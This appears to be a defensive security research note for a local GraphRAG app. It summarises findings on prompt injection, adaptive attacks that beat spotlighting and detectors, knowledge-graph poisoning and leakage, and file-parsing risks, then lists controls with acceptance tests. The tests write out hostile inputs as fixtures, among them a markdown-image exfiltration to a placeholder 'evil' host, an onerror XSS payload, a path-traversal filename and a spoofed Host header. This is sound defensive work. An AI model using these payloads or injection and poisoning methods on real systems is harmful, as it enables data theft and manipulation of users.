# R7 Security (defensive), 2027-01-01

Tags: [primary-read] = source opened (via a summarising fetch tool, so exact figures deserve a re-check before publication); [local] = checked on this machine; [unverified] = my background knowledge or design reasoning, not sourced.

## Findings

**Prompt injection**
- OWASP LLM01 lists constrained behaviour, validated output formats, input/output filtering, least privilege, human approval, labelling external content and adversarial testing, and says no fool-proof prevention is known [primary-read].
- Spotlighting (Hines et al.): delimiting roughly halved attack success on GPT-3.5 and the authors do not recommend it alone; datamarking and base64 encoding did much better; encoding hurts weaker models [primary-read].
- "The Attacker Moves Second" (2025): adaptive attacks exceeded 95% success against spotlighting and prompt sandwiching, and broke most detectors and trained defences [primary-read]. So prompt-side measures are noise reduction, not a boundary.

**Graph poisoning**
- GRAGPOISON: an attacker who can only append text reached up to 98% success on GraphRAG by injecting false relations plus supporting entities. Paraphrasing and perplexity filters barely helped; provenance-aware trust scoring was best (89% to 46% on one dataset) [primary-read].
- Implication: our required quote-level provenance proves a document *said* something, not that it is true [unverified, reasoning].

**Graph leakage**
- GraphRAG and LightRAG leaked far more entities/relations to query-only extraction than naive RAG, mostly via generated descriptions; system prompts barely helped. The paper does not study access control [primary-read].
- Any artefact derived from several documents (merged description, community summary, edge weight, degree, count, community membership, embedding, cached answer) can carry information from a document the reader may not see [unverified, reasoning].

**Files**
- OWASP: extension allowlist, signature check (neither sufficient), server-generated names, size limits including decompressed size, storage outside webroot [primary-read].
- Python XML: recent expat limits billion-laughs; stdlib parsers do not fetch external entities; lxml allows local-file entity access by default and does not stop decompression bombs; defusedxml is advised for stdlib parsing [primary-read]. Local expat is 2.10.0 [local]. Which parser each Office library uses, and its flags, must be checked in code [unverified].
- LibreOffice has many 2026 advisories triggered by opening or converting (macro execution, local file read, SSRF, arbitrary write), fixed in 26.2.x/26.8.x [primary-read]. Installed: Ubuntu package 4:24.2.7-0ubuntu0.24.04.7 [local]; which fixes it backports was not checked, so assume exploitable.
- `unshare -rn` (no-network user namespace) works here; `bwrap` was not found [local].

**Localhost**
- Loopback binding does not stop the user's browser: DNS rebinding hit the MCP TypeScript SDK (CVE-2025-66414) because Host validation was off by default on unauthenticated localhost servers [primary-read].

## Recommendation: controls and acceptance tests

Priority: P0 = before any real document is loaded.

| ID | Pri | Control | Acceptance test |
|---|---|---|---|
| I1 | P0 | LLM has no tools, network or filesystem; extraction and answering return schema-validated JSON only | Fake provider returns a tool call / extra fields: rejected, nothing executed |
| I2 | P0 | Every quote must be a substring (after defined normalisation) of its cited chunk; citation IDs must be in the retrieved set | Fabricated quote or foreign chunk ID is dropped and counted |
| I3 | P1 | Per-request random delimiters, strip them from input, system/data separation; datamarking optional and measured | Document containing a closing delimiter cannot appear outside the data block in the built prompt |
| I4 | P0 | Render answers without remote loads: no images, raw HTML or auto-links | Provider returns `![x](http://evil/?q=..)`: browser test sees zero external requests |
| P1g | P1 | Confidence counts distinct source documents (content-hash dedup), not mentions; conflicting relations are both kept and flagged | Same false claim repeated 20 times in one file counts once; contradiction is shown |
| P2g | P1 | Document trust label; deleting a document removes every derived node, edge, summary, vector and cache entry | Ingest poison, delete it: store dump contains none of its unique strings |
| F1 | P0 | Allowlist pdf/docx/xlsx/pptx/txt/md/images + signature; cap upload bytes while streaming (e.g. 25 MB) | Renamed executable and oversize body are rejected; no partial file remains |
| F2 | P0 | Before parsing OOXML, inspect zip: entries <= 2000, total inflated <= 200 MB, ratio <= 100 (tune), no nested archive, no `..`/absolute names; enforce while reading, not from headers | Bomb, lying-header and traversal fixtures all rejected under memory limit |
| F3 | P0 | Reject DTD/entities in all XML parts; lxml `resolve_entities=False, no_network=True` | XXE fixture in docx/xlsx/pptx/svg never yields a canary file's content |
| F4 | P0 | UUID storage names outside web root; original name is metadata only | Upload named `../../x` writes only inside the store |
| F5 | P0 | Caps: PDF pages (e.g. 500), image pixels, OCR pages, extracted characters, job wall time, 1 concurrent conversion | Over-limit fixtures fail cleanly; API stays responsive |
| F6 | P0 | soffice/tesseract: argv list (no shell), fresh temporary profile and workdir, no network (`unshare -rn`), `prlimit` CPU/memory/file size, minimal env without keys, kill process group on timeout. Also restrict filesystem (separate user or bwrap/container). Fail closed if unavailable | Child cannot connect out, sees no API key env var, is killed on timeout; canary file outside workdir is unreadable |
| F7 | P1 | Do not use LibreOffice for native docx/xlsx/pptx; legacy formats off by default; patched LibreOffice | With soffice absent from PATH, docx/xlsx/pptx ingest still passes |
| A1 | P0 | Default to single-user. If ACLs exist: filter documents *before* retrieval and traversal; build descriptions, weights, degrees and counts from permitted provenance only; community summaries per permission scope (or disabled); cache key includes permission-set and corpus version | Users A/B with a canary only in B's document: A's answers, graph JSON, neighbour list, counts, summaries and cache hits never contain it or reveal the edge; revocation takes effect immediately |
| W1 | P0 | Bind 127.0.0.1 only; exact Host allowlist (with port) | Request with `Host: evil.test` returns 4xx; socket test shows no non-loopback listener |
| W2 | P0 | No wildcard CORS; require exact Origin on state-changing requests and WebSockets | Foreign-origin POST, including `multipart/form-data`, is rejected and changes nothing |
| W3 | P1 | Per-install token in a header for all API calls | Request without token returns 401 |
| U1 | P0 | Escape all document, entity and filename strings (graph tooltips and labels too); no `innerHTML`; CSP `default-src 'self'` | `<img src=x onerror=..>` as entity name and filename: no script runs, shown as text |
| S1 | P0 | Keys from env or 0600 file outside repo; never returned by API or logged; send to allowlisted provider hosts only | Grep of logs, API responses and `git ls-files` for a canary key is empty |
| S2 | P0 | Offline mode makes no network calls; UI states when text leaves the machine | Full test suite passes with networking disabled |
| D1 | P1 | Lockfiles with hashes; `pip-audit` and `npm audit` run locally (no CI) | Local check script fails on a known-vulnerable pin |
| L1 | P1 | Audit log: time, action, IDs, counts, outcome. No text, quotes, queries, prompts or filenames | Canary in document and query is absent from all logs, including error traces |
| B1 | P2 | Consistent snapshot (database backup API) of store plus originals, 0600, excluded from git | Backup, wipe, restore: counts and hashes match; deleted-document policy for old backups documented |

## Trade-offs
- Per-scope summaries multiply LLM cost; single-user is the honest choice unless ACLs are required.
- Datamarking/encoding may hurt extraction and quote matching; apply only to the prompt copy.
- Strict caps reject some legitimate large files; make them configurable.

## Residual risk
- Injection and poisoning remain open: a document can still bias extraction or answers with validly quoted false statements. Label outputs as claims from sources.
- Namespaces plus rlimits are not a full sandbox; a parser or converter memory-corruption exploit may read whatever the user account can. PDF and image libraries in-process carry the same risk.
- Local malware or another process under the same account can read the store, keys and token. Encryption at rest is out of scope.
- Cloud providers receive retrieved text in online mode.

## Contradictions / uncertainties
- Spotlighting's strong static results conflict with adaptive results; trust the latter.
- Poisoning/extraction figures are dataset- and model-specific; nothing was measured on this app.
- Numeric limits are starting proposals. No container testing here (no Docker daemon).
